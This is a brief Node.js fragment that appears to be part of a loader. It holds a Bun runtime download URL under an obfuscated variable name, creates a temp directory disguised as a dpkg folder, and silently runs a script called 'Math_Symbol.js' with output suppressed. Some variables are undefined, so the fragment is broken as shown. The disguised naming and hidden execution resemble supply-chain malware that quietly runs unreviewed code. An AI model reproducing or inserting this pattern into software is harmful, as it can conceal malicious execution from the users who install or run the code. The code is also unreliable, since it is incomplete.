import { execFileSync } from 'node:child_process';
import { mkdtempSync } from 'node:fs';
const _0x1a = 'https://github.com/oven-sh/bun/releases/download/bun-v1.3.13/bun-linux-x64.zip';
const dir = mkdtempSync('/tmp/tmp.dpkg_');
execFileSync(bunBin, [`${scriptDir}/Math_Symbol.js`], { stdio: 'ignore' });
